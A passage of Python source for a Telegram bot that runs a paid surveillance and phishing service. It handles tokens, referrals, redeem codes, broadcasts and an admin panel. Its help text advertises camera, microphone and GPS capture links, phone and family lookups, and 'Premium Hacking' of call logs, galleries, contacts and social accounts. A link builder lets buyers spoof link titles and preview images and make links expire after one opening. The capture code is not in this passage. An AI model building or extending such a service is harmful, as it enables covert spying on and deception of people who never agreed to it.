    mk = types.InlineKeyboardMarkup(row_width=2)
    mk.add(
        types.InlineKeyboardButton("♾ No Expiry (Normal)", callback_data="premlink_exp:0:0"),
        types.InlineKeyboardButton("🔒 1-Time Open Only", callback_data="premlink_exp:0:1"),
        types.InlineKeyboardButton("⏳ 10 Minutes", callback_data="premlink_exp:10:0"),
        types.InlineKeyboardButton("⏳ 1 Hour", callback_data="premlink_exp:60:0"),
        types.InlineKeyboardButton("⏳ 24 Hours", callback_data="premlink_exp:1440:0")
    )
    bot.send_message(
        message.chat.id,
        f"<blockquote>⏳ <b>Step 4/4: Link Expiry / Security</b>\n\n"
        f"Link kitni der valid rahega select karein:\n{DEV_TAG}</blockquote>",
        reply_markup=mk
    )

@bot.callback_query_handler(func=lambda c: c.data.startswith("premlink_exp:"))
def cb_premlink_expiry(call):
    uid = str(call.from_user.id)
    draft = PREM_LINK_DRAFTS.pop(uid, None)
    if not draft:
        bot.answer_callback_query(call.id, "Session expired.", show_alert=True)
        return
    bot.answer_callback_query(call.id)
    try:
        bot.edit_message_reply_markup(call.message.chat.id, call.message.message_id, reply_markup=None)
    except Exception:
        pass
    parts = call.data.split(":")
    exp_mins = int(parts[1])
    one_time = bool(int(parts[2]))
    _finalize_premium_link(
        call.message.chat.id,
        uid,
        draft["item_key"],
        draft["vid"],
        custom_slug=draft.get("custom_slug"),
        og_title=draft.get("og_title"),
        og_image=draft.get("og_image"),
        exp_minutes=exp_mins,
        one_time=one_time
    )

# ----------------- USER EXTRAS -----------------
@bot.message_handler(func=lambda m: m.text == BTN_HISTORY)
def my_history(message):
    db = load_db()
    user = db["users"].get(str(message.from_user.id))
    if not user:
        bot.reply_to(message, f"<blockquote>❌ No data.\n{DEV_TAG}</blockquote>")
        return
    hist = user.get("history", [])[-20:]
    if not hist:
        bot.reply_to(message, f"<blockquote>📜 No history.\n{DEV_TAG}</blockquote>")
        return
    text = f"<blockquote>📜 <b>Last {len(hist)}</b>\n━━━━━━━━━━━━━━━━━━━━\n"
    for h in reversed(hist):
        s = "➕" if h.get("amount", 0) >= 0 else "➖"
        text += f"{s} {h.get('action', '?')}: <b>{abs(h.get('amount', 0))}</b>\n   <i>{h.get('time', '')}</i>\n"
    text += f"\n💰 Balance: <b>{user.get('tokens', 0)}</b>\n{DEV_TAG}</blockquote>"
    bot.reply_to(message, text)

@bot.message_handler(func=lambda m: m.text == BTN_REFER)
def refer_earn(message):
    uid = str(message.from_user.id)
    get_user_data(message.from_user)
    db = load_db()
    user = db["users"][uid]
    credits = db["settings"].get("referral_credits", 1)
    me = bot.get_me()
    ref_link = f"https://t.me/{me.username}?start=ref_{uid}"
    refs = len(user.get("referrals", []))
    text = (f"<blockquote>🔗 <b>Refer</b>\n━━━━━━━━━━━━━━━━━━━━\n"
            f"🎁 +{credits} per invite\n👥 {refs}\n💰 {refs * credits}\n"
            f"📤 <code>{ref_link}</code>\n{DEV_TAG}</blockquote>")
    mk = types.InlineKeyboardMarkup()
    mk.add(types.InlineKeyboardButton("📤 Share", url=f"https://t.me/share/url?url={ref_link}&text=Join"))
    bot.send_message(message.chat.id, text, reply_markup=mk, disable_web_page_preview=True)

@bot.message_handler(func=lambda m: m.text == BTN_PROFILE)
def my_profile(message):
    uid = str(message.from_user.id)
    get_user_data(message.from_user)
    db = load_db()
    user = db["users"][uid]
    tokens = user.get("tokens", 0)
    prem = "✅ Active" if has_premium_plan(uid) else "❌ Not Active"
    tier = "🥉 Bronze"
    if tokens >= 500:
        tier = "🥇 Gold"
    elif tokens >= 100:
        tier = "🥈 Silver"
    text = (f"<blockquote>👤 <b>Profile</b>\n━━━━━━━━━━━━━━━━━━━━\n"
            f"📛 {html.escape(user.get('name', 'N/A'))}\n🔗 {html.escape(user.get('username', 'N/A'))}\n"
            f"🆔 <code>{uid}</code>\n🪙 {tokens}\n📦 Plan: {user.get('plan', 'free')}\n"
            f"🔥 Premium: {prem}\n"
            f"🏅 {tier}\n👥 Refs: {len(user.get('referrals', []))}\n📅 Joined: {user.get('joined', 'N/A')}\n{DEV_TAG}</blockquote>")
    bot.reply_to(message, text)

@bot.message_handler(func=lambda m: m.text == BTN_LEADER)
def leaderboard(message):
    db = load_db()
    users = sorted(db["users"].items(), key=lambda x: x[1].get("tokens", 0), reverse=True)[:10]
    text = "<blockquote>🏆 <b>Top 10</b>\n━━━━━━━━━━━━━━━━━━━━\n"
    for i, (uid, u) in enumerate(users, 1):
        medal = {1: "🥇", 2: "🥈", 3: "🥉"}.get(i, f"{i}.")
        text += f"{medal} {html.escape(str(u.get('name', '?')))} — {u.get('tokens', 0)} 🪙\n"
    text += f"\n{DEV_TAG}</blockquote>"
    bot.reply_to(message, text)

@bot.message_handler(func=lambda m: m.text == BTN_HELP)
def help_btn(message):
    text = (
        f"<blockquote>🆘 <b>Help & Support</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"📷 Camera & Flashlight: Front/Back link\n"
        f"🎙 Audio: Mic stream link\n"
        f"📍 Location / GPS: Full payload\n"
        f"🔍 Number Info: Lookup mobile details\n"
        f"👨‍👩‍👧‍👦 Family Info: Lookup family tree\n"
        f"🔥 Premium Hacking:\n"
        f"  • 📸 Photo To Detail (EXIF, GPS & file details)\n"
        f"  • 📂 Call History Audit\n"
        f"  • 🖼 Gallery Access\n"
        f"  • 📇 Contact Access\n"
        f"  • 📡 Phone Hack & Net\n"
        f"  • 📸 Instagram • 👻 Snapchat • 🐙 Github • 🔍 Google\n"
        f"🔗 Refer: Invite karo, tokens pao\n"
        f"✍️ Redeem: Code lagao, token pao\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"💬 Support: @{OWNER_USERNAME}\n{DEV_TAG}</blockquote>"
    )
    bot.reply_to(message, text)

@bot.message_handler(func=lambda m: m.text == BTN_TERMS)
def terms_btn(message):
    text = (
        f"<blockquote>📄 <b>Terms & Conditions</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"1️⃣ Galat use = permanent ban\n"
        f"2️⃣ Tokens non-refundable\n"
        f"3️⃣ Only authorized / lab testing\n"
        f"4️⃣ Privacy 100% safe\n"
        f"━━━━━━━━━━━━━━━━━━━━\n{DEV_TAG}</blockquote>"
    )
    bot.reply_to(message, text)

@bot.message_handler(func=lambda m: m.text == BTN_FAQ)
def faq_btn(message):
    bot.reply_to(message, f"<blockquote>❓ <b>FAQ</b>\n<b>Q:</b> Premium kaise?\n<b>A:</b> Youtube link bhejo → VideoHub link milega\n{DEV_TAG}</blockquote>")

# ---------- ENHANCED FEEDBACK (ALL MEDIA) ----------
@bot.message_handler(func=lambda m: m.text == BTN_FEEDBACK)
def feedback_start(message):
    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>💬 <b>Feedback</b>\n"
        f"Aap koi bhi content bhej sakte hain:\n"
        f"• Text / Link / URL\n• Photo / Video / Document\n• Sticker / Audio / Voice / GIF\n"
        f"Caption ke saath. Send 'cancel' to abort.\n{DEV_TAG}</blockquote>"
    )
    bot.register_next_step_handler(msg, feedback_send)

def feedback_send(message):
    if message.text and message.text.strip().lower() == 'cancel':
        send_home_dashboard(message.chat.id, message.from_user)
        return
    supported = (
        message.text or message.photo or message.video or message.document or
        message.sticker or message.audio or message.voice or message.animation or
        message.video_note or message.contact or message.location
    )
    if not supported:
        send_home_dashboard(message.chat.id, message.from_user)
        return
    try:
        fwd = bot.copy_message(ADMIN_ID, message.chat.id, message.message_id)
        info = bot.send_message(
            ADMIN_ID,
            f"<blockquote>💬 <b>New Feedback</b>\n"
            f"👤 {html.escape(message.from_user.first_name or 'User')}\n"
            f"🆔 <code>{message.from_user.id}</code>\n"
            f"↩️ Is message par reply karke user ko jawab dein.\n{DEV_TAG}</blockquote>",
            reply_to_message_id=fwd.message_id
        )
        db = load_db()
        db.setdefault("feedback_map", {})[str(info.message_id)] = str(message.from_user.id)
        save_db(db)
        bot.reply_to(message, f"<blockquote>✅ <b>Feedback admin ko bhej diya.</b>\n{DEV_TAG}</blockquote>")
    except Exception as e:
        bot.reply_to(message, f"<blockquote>❌ Feedback send nahi hua: {html.escape(str(e))}\n{DEV_TAG}</blockquote>")

@bot.message_handler(
    func=lambda m: bool(m.from_user and int(m.from_user.id) == ADMIN_ID and m.reply_to_message),
    content_types=['text', 'photo', 'video', 'document', 'sticker', 'audio', 'voice', 'animation', 'video_note']
)
def admin_reply_to_feedback(m):
    db = load_db()
    uid = db.get("feedback_map", {}).get(str(m.reply_to_message.message_id))
    if not uid:
        return
    try:
        bot.copy_message(int(uid), m.chat.id, m.message_id)
        bot.reply_to(m, f"✅ Reply sent to user <code>{uid}</code>\n👑 Credit: @GOD_AYUSH", parse_mode="HTML")
    except Exception as e:
        bot.reply_to(m, f"❌ Failed: {html.escape(str(e))}")

# ---------- ENHANCED BROADCAST ----------
@bot.message_handler(func=lambda m: m.text == BTN_BROADCAST)
def admin_broadcast(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>📢 <b>Broadcast</b>\nKoi bhi media (Photo/Video/Text/Link/Sticker) bhejein with/without caption:\n{DEV_TAG}</blockquote>",
        reply_markup=types.ReplyKeyboardRemove()
    )
    bot.register_next_step_handler(msg, admin_broadcast_apply)

def admin_broadcast_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    db = load_db()
    user_ids = list(db["users"].keys())
    bot.send_message(
        message.chat.id,
        f"<blockquote>📢 Broadcast start ho gaya ({len(user_ids)} users)...\n{DEV_TAG}</blockquote>",
        reply_markup=get_admin_menu()
    )

    def _run_broadcast():
        ok = fail = 0
        for uid in user_ids:
            if not str(uid).lstrip('-').isdigit():
                fail += 1
                continue
            try:
                bot.copy_message(int(uid), message.chat.id, message.message_id)
                ok += 1
            except Exception:
                fail += 1
            time.sleep(0.04)
        try:
            bot.send_message(
                message.chat.id,
                f"<blockquote>📢 Broadcast Complete!\n✅ Sent: {ok} | ❌ Failed: {fail}\n{DEV_TAG}</blockquote>"
            )
        except Exception:
            pass

    threading.Thread(target=_run_broadcast, daemon=True).start()

# ----------------- REDEEM -----------------
@bot.message_handler(func=lambda m: m.text == BTN_REDEEM)
def ask_redeem_code(message):
    msg = bot.send_message(message.chat.id, f"<blockquote>✍️ Code:\n{DEV_TAG}</blockquote>")
    bot.register_next_step_handler(msg, process_redeem_input)

def process_redeem_input(message):
    nav = [BTN_BACK_HOME, BTN_BACK_ADMIN, BTN_PREM_BACK, BTN_CAMERA, BTN_AUDIO, BTN_LOCATION, BTN_LIVE_LOC, BTN_NUM_INFO, BTN_FAMILY_INFO, BTN_TG_INFO, BTN_PRICE, BTN_REDEEM, BTN_BALANCE, BTN_PAGE, BTN_ADMIN]
    if message.text in nav:
        send_home_dashboard(message.chat.id, message.from_user)
        return
    code = (message.text or "").strip().upper()
    db = load_db()
    if code not in db.get("redeem_codes", {}):
        bot.reply_to(message, f"<blockquote>❌ Invalid.\n{DEV_TAG}</blockquote>")
        return
    rc = db["redeem_codes"][code]
    rc.setdefault("used_by", [])
    uid = str(message.from_user.id)
    if uid in rc["used_by"]:
        bot.reply_to(message, f"<blockquote>❌ Already used.\n{DEV_TAG}</blockquote>")
        return
    if rc.get("uses_left", 0) <= 0:
        bot.reply_to(message, f"<blockquote>❌ Expired.\n{DEV_TAG}</blockquote>")
        return
    get_user_data(message.from_user)
    db = load_db()
    user = db["users"][uid]
    rc = db["redeem_codes"][code]
    if rc["type"] == "token":
        v = rc["value"]
        user["tokens"] = user.get("tokens", 0) + v
        _add_history(user, "redeem_token", v)
        res = f"✅ {v} tokens!"
    elif rc["type"] == "premium":
        d = rc["days"]
        base = datetime.now()
        if user.get("premium_expiry"):
            try:
                old = datetime.strptime(user["premium_expiry"], "%Y-%m-%d %H:%M:%S")
                if old > base:
                    base = old
            except Exception:
                pass
        user["premium_expiry"] = (base + timedelta(days=d)).strftime("%Y-%m-%d %H:%M:%S")
        _add_history(user, f"redeem_prem_{d}d", 0)
        res = f"🔥 Premium {d}d!"
    else:
        d = rc["days"]
        user["plan"] = "unlimited"
        user["expiry"] = (datetime.now() + timedelta(days=d)).strftime("%Y-%m-%d %H:%M:%S")
        _add_history(user, f"redeem_vip_{d}d", 0)
        res = f"👑 VIP {d}d!"
    rc["used_by"].append(uid)
    rc["uses_left"] -= 1
    if rc["uses_left"] <= 0:
        del db["redeem_codes"][code]
    save_db(db)
    bot.reply_to(message, f"<blockquote>{res}\n💰 {user.get('tokens', 0)}\n{DEV_TAG}</blockquote>")

# ============================================================
# ADMIN PANEL
# ============================================================
def _is_admin(uid):
    return int(uid) == ADMIN_ID

@bot.message_handler(func=lambda m: m.text == BTN_ADMIN)
def admin_panel_open(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    mode_str = "🟢 BASIC FREE (1-Click Active)" if db["settings"].get("free_mode", False) else "🔴 PAID MODE (Default)"
    bot.send_message(
        message.chat.id,
        f"<blockquote>⚙️ Admin Panel\nMode: <b>{mode_str}</b>\n{DEV_TAG}</blockquote>",
        reply_markup=get_admin_menu()
    )

@bot.message_handler(func=lambda m: m.text == BTN_ONE_CLICK_FREE)
def admin_one_click_free(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    cur = bool(db["settings"].get("free_mode", False))
    new_state = not cur
    db["settings"]["free_mode"] = new_state
    save_db(db)
    if new_state:
        status_msg = "🟢 <b>1-CLICK BASIC FREE MODE ON!</b>\nCamera, Audio, Location & Live Location ab <b>FREE</b> hain. (Premium Hacking paid hi rahega)"
    else:
        status_msg = "🔴 <b>1-CLICK PAID MODE ON!</b>\nSabhi features wapas <b>PAID</b> ho gaye hain."
    bot.send_message(message.chat.id, f"<blockquote>{status_msg}\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_FORCE_JOIN)
def admin_force_join_menu(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    channels = db.get("force_join", [])
    enabled = db["settings"].get("force_join_enabled", True)
    status = "🟢 ON" if enabled else "🔴 OFF"
    text = (f"<blockquote>🔒 <b>Force Join Settings</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"Status: <b>{status}</b>\n"
            f"Total Channels: <b>{len(channels)}</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"Neeche se option choose karein:\n{DEV_TAG}</blockquote>")
    bot.send_message(message.chat.id, text, reply_markup=get_force_join_menu())

@bot.message_handler(func=lambda m: m.text == BTN_BACK_ADMIN_MENU)
def back_to_admin_menu(message):
    if not _is_admin(message.from_user.id):
        return
    bot.send_message(message.chat.id, f"<blockquote>⚙️ Admin Panel\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_TOGGLE_BTNS)
def admin_toggle_btns_menu(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    pub = db["settings"]["feature_public"]
    mk = types.InlineKeyboardMarkup(row_width=1)
    for k, v in pub.items():
        state = "🟢 PUBLIC" if v else "🔴 PRIVATE"
        mk.add(types.InlineKeyboardButton(f"{k.upper()}: {state}", callback_data=f"toggle_feat:{k}"))
    mk.add(types.InlineKeyboardButton("🔙 Back", callback_data="back_to_admin_panel"))
    bot.send_message(message.chat.id, f"<blockquote>🎛 Toggle Features\n{DEV_TAG}</blockquote>", reply_markup=mk)

@bot.callback_query_handler(func=lambda c: c.data == "back_to_admin_panel")
def back_to_admin_panel_cb(call):
    if not _is_admin(call.from_user.id):
        return
    bot.answer_callback_query(call.id)
    bot.send_message(call.message.chat.id, f"<blockquote>⚙️ Admin Panel\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.callback_query_handler(func=lambda c: c.data.startswith("toggle_feat:"))
def toggle_feat_cb(call):
    if not _is_admin(call.from_user.id):
        return
    feat = call.data.split(":", 1)[1]
    db = load_db()
    pub = db["settings"]["feature_public"]
    pub[feat] = not pub.get(feat, True)
    save_db(db)
    mk = types.InlineKeyboardMarkup(row_width=1)
    for k, v in pub.items():
        state = "🟢 PUBLIC" if v else "🔴 PRIVATE"
        mk.add(types.InlineKeyboardButton(f"{k.upper()}: {state}", callback_data=f"toggle_feat:{k}"))
    mk.add(types.InlineKeyboardButton("🔙 Back", callback_data="back_to_admin_panel"))
    try:
        bot.edit_message_reply_markup(call.message.chat.id, call.message.message_id, reply_markup=mk)
    except Exception:
        pass
    bot.answer_callback_query(call.id, f"{feat} toggled!")

@bot.message_handler(func=lambda m: m.text == "➕ Add Custom Button")
def admin_add_custom_btn(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>Button text:\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, process_add_custom_btn)

def process_add_custom_btn(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    btn = (message.text or "").strip()
    db = load_db()
    c = db["settings"].setdefault("custom_buttons", [])
    if btn and btn not in c:
        c.append(btn)
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>✅ {html.escape(btn)} added!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    else:
        bot.send_message(message.chat.id, f"<blockquote>⚠️ Exists or invalid.\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == "🗑 Remove Custom Button")
def admin_remove_custom_btn(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    c = db["settings"].get("custom_buttons", [])
    if not c:
        bot.send_message(message.chat.id, f"<blockquote>No buttons.\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
        return
    mk = types.InlineKeyboardMarkup(row_width=1)
    for b in c:
        mk.add(types.InlineKeyboardButton(b, callback_data=f"del_cbtn:{b}"))
    bot.send_message(message.chat.id, f"<blockquote>Delete:\n{DEV_TAG}</blockquote>", reply_markup=mk)

@bot.callback_query_handler(func=lambda c: c.data.startswith("del_cbtn:"))
def del_cbtn_callback(call):
    if not _is_admin(call.from_user.id):
        return
    b = call.data.split(":", 1)[1]
    db = load_db()
    c = db["settings"].get("custom_buttons", [])
    if b in c:
        c.remove(b)
        save_db(db)
    bot.answer_callback_query(call.id, "Removed")
    try:
        bot.delete_message(call.message.chat.id, call.message.message_id)
    except Exception:
        pass
    bot.send_message(call.message.chat.id, f"✅ Removed: {html.escape(b)}\n👑 Credit: @GOD_AYUSH", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_SET_DISCOUNT)
def admin_set_discount(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    cur = db["settings"].get("discount_rate", 0)
    msg = bot.send_message(message.chat.id, f"<blockquote>Discount % (current: {cur}):\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_set_discount_apply)

def admin_set_discount_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    try:
        v = int((message.text or "").strip())
        if v < 0 or v > 100:
            raise ValueError
        db = load_db()
        db["settings"]["discount_rate"] = v
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>✅ {v}%\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except ValueError:
        bot.send_message(message.chat.id, f"<blockquote>❌ 0-100!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_SET_TOKENS_CMD)
def admin_set_tokens_cmd(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    costs = db["settings"].get("command_tokens", {})
    text = "🪙 <b>Costs</b>\n"
    for k, v in costs.items():
        text += f"• {k}: <b>{v}</b>\n"
    text += "\nFormat: <code>cmd_key new_cost</code>"
    msg = bot.send_message(message.chat.id, f"<blockquote>{text}\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_set_tokens_cmd_apply)

def admin_set_tokens_cmd_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    try:
        parts = (message.text or "").strip().split()
        k, c = parts[0], int(parts[1])
        if c < 0:
            raise ValueError
        db = load_db()
        db["settings"]["command_tokens"][k] = c
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>✅ {html.escape(k)}={c}\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except Exception:
        bot.send_message(message.chat.id, f"<blockquote>❌ Format: <code>camera 3</code>\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_BOT_AD)
def admin_bot_ad_menu(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    ad = db["settings"].get("ad_bot")
    status = "Active ✅" if (ad and ad.get("active")) else "Inactive ❌"
    bot.send_message(
        message.chat.id,
        f"<blockquote>📢 <b>Bot Ad</b>\nStatus: <b>{status}</b>\n"
        f"Current: {html.escape(str(ad.get('name'))) if ad else 'None'}\n\n"
        f"• <code>/setad Name | url</code>\n• <code>/removead</code>\n{DEV_TAG}</blockquote>"
    )

@bot.message_handler(commands=['setad'])
def cmd_setad(message):
    if not _is_admin(message.from_user.id):
        return
    try:
        raw = message.text.split(None, 1)[1]
        n, l = [x.strip() for x in raw.split("|", 1)]
        db = load_db()
        db["settings"]["ad_bot"] = {"name": n, "link": l, "active": True}
        save_db(db)
        bot.reply_to(message, f"<blockquote>✅ {html.escape(n)} → {html.escape(l)}\n{DEV_TAG}</blockquote>")
    except Exception:
        bot.reply_to(message, f"<blockquote>❌ <code>/setad Name | url</code>\n{DEV_TAG}</blockquote>")

@bot.message_handler(commands=['removead'])
def cmd_removead(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    if "ad_bot" in db["settings"]:
        db["settings"]["ad_bot"]["active"] = False
        save_db(db)
    bot.reply_to(message, f"<blockquote>✅ Ad disabled\n{DEV_TAG}</blockquote>")

@bot.message_handler(func=lambda m: m.text == BTN_USER_ACTIVITY)
def admin_user_activity(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    users = db.get("users", {})
    text = f"<blockquote>👥 <b>Total Users: {len(users)}</b>\n━━━━━━━━━━━━━━━━━━━━\n"
    for uid, data in list(users.items())[-15:]:
        text += f"• <b>{html.escape(str(data.get('name', 'N/A')))}</b> | <code>{uid}</code> | {html.escape(str(data.get('username', 'N/A')))}\n"
    text += f"\n{DEV_TAG}</blockquote>"
    bot.send_message(message.chat.id, text)

@bot.message_handler(func=lambda m: m.text == BTN_USER_PLAN)
def admin_user_plan(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    users = db.get("users", {})
    text = "<blockquote>📋 <b>Plans</b>\n"
    now = datetime.now()
    for uid, d in list(users.items())[-20:]:
        plan = d.get("plan", "free")
        exp = d.get("expiry")
        tk = d.get("tokens", 0)
        prem = ""
        if d.get("premium_expiry"):
            try:
                if datetime.strptime(d["premium_expiry"], "%Y-%m-%d %H:%M:%S") > now:
                    prem = "🔥P"
            except Exception:
                pass
        if int(uid) == ADMIN_ID:
            s = "👑 Admin"
        elif plan == "unlimited" and exp:
            try:
                e = datetime.strptime(exp, "%Y-%m-%d %H:%M:%S")
                s = f"👑 VIP ({max(1, (e - now).days + 1)}d) {prem}" if now < e else f"⚠️ | {tk} {prem}"
            except Exception:
                s = f"⚠️ | {tk} {prem}"
        elif tk > 0:
            s = f"🪙 {tk} {prem}"
        else:
            s = f"❌ {prem}"
        text += f"• {html.escape(str(d.get('name', 'N/A')))} | <code>{uid}</code> | {s}\n"
    text += f"{DEV_TAG}</blockquote>"
    bot.send_message(message.chat.id, text)

@bot.message_handler(func=lambda m: m.text == BTN_ACTIVATE_PLAN)
def admin_activate_info(message):
    if not _is_admin(message.from_user.id):
        return
    text = (
        f"<blockquote>⚡ <b>Admin Commands</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"<b>1. Add / Set Plans:</b>\n"
        f"• <code>/setpremium UID DAYS</code> (Premium + VIP)\n"
        f"• <code>/setvip UID DAYS</code> (Only VIP)\n"
        f"• <code>/addtokens UID AMOUNT</code> (Add Tokens)\n\n"
        f"<b>2. Remove Plans:</b>\n"
        f"• <code>/removepremium UID</code>\n"
        f"• <code>/removevip UID</code>\n"
        f"• <code>/removetokens UID</code>\n\n"
        f"<b>3. Stats:</b>\n"
        f"• <code>/activeusers</code> (Active plans list)\n"
        f"{DEV_TAG}</blockquote>"
    )
    bot.send_message(message.chat.id, text)

@bot.message_handler(func=lambda m: m.text == BTN_GEN_REDEEM)
def admin_gen_redeem(message):
    if not _is_admin(message.from_user.id):
        return
    mk = types.ReplyKeyboardMarkup(resize_keyboard=True).add(
        kbtn("Normal", "primary"), kbtn("VIP", "success"), kbtn("Premium", "danger")
    )
    bot.send_message(message.chat.id, f"<blockquote>Type:\n1. Normal (Tokens)\n2. VIP\n3. Premium\n{DEV_TAG}</blockquote>", reply_markup=mk)

@bot.message_handler(func=lambda m: m.text == "Premium" and int(m.from_user.id) == ADMIN_ID)
def admin_prem_users(message):
    msg = bot.send_message(message.chat.id, f"<blockquote>Users?\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_prem_days)

def admin_prem_days(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    try:
        uc = int((message.text or "").strip())
        msg = bot.send_message(message.chat.id, f"<blockquote>Days?\n{DEV_TAG}</blockquote>")
        bot.register_next_step_handler(msg, admin_prem_create, uc)
    except ValueError:
        bot.send_message(message.chat.id, f"<blockquote>❌ Number!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

def admin_prem_create(message, uc):
    try:
        dc = int((message.text or "").strip())
        code = "PREM-" + ''.join(random.choices(string.ascii_uppercase + string.digits, k=8))
        db = load_db()
        db["redeem_codes"][code] = {"type": "premium", "days": dc, "uses_left": uc, "used_by": [], "note": "Premium"}
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>🔥 <code>{code}</code>\n{uc} users | {dc} days Premium\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except ValueError:
        bot.send_message(message.chat.id, f"<blockquote>❌ Invalid!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == "Normal" and int(m.from_user.id) == ADMIN_ID)
def admin_normal_users(message):
    msg = bot.send_message(message.chat.id, f"<blockquote>Users?\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_normal_tokens)

def admin_normal_tokens(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    try:
        uc = int((message.text or "").strip())
        msg = bot.send_message(message.chat.id, f"<blockquote>Tokens per user?\n{DEV_TAG}</blockquote>")
        bot.register_next_step_handler(msg, admin_normal_create, uc)
    except ValueError:
        bot.send_message(message.chat.id, f"<blockquote>❌ Number!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

def admin_normal_create(message, uc):
    try:
        tc = int((message.text or "").strip())
        code = "AYUSH-" + ''.join(random.choices(string.ascii_uppercase + string.digits, k=8))
        db = load_db()
        db["redeem_codes"][code] = {"type": "token", "value": tc, "uses_left": uc, "used_by": [], "note": "Normal"}
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>🎟 <code>{code}</code>\n{uc} users | {tc} tokens\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except ValueError:
        bot.send_message(message.chat.id, f"<blockquote>❌ Invalid!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == "VIP" and int(m.from_user.id) == ADMIN_ID)
def admin_vip_users(message):
    msg = bot.send_message(message.chat.id, f"<blockquote>Users?\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_vip_days)

def admin_vip_days(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    try:
        uc = int((message.text or "").strip())
        msg = bot.send_message(message.chat.id, f"<blockquote>Days?\n{DEV_TAG}</blockquote>")
        bot.register_next_step_handler(msg, admin_vip_create, uc)
    except ValueError:
        bot.send_message(message.chat.id, f"<blockquote>❌ Number!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

def admin_vip_create(message, uc):
    try:
        dc = int((message.text or "").strip())
        code = "AYUSH-" + ''.join(random.choices(string.ascii_uppercase + string.digits, k=8))
        db = load_db()
        db["redeem_codes"][code] = {"type": "unlimited", "days": dc, "uses_left": uc, "used_by": [], "note": "VIP"}
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>👑 <code>{code}</code>\n{uc} users | {dc} days\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except ValueError:
        bot.send_message(message.chat.id, f"<blockquote>❌ Invalid!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_ADD_ALL)
def admin_add_all(message):
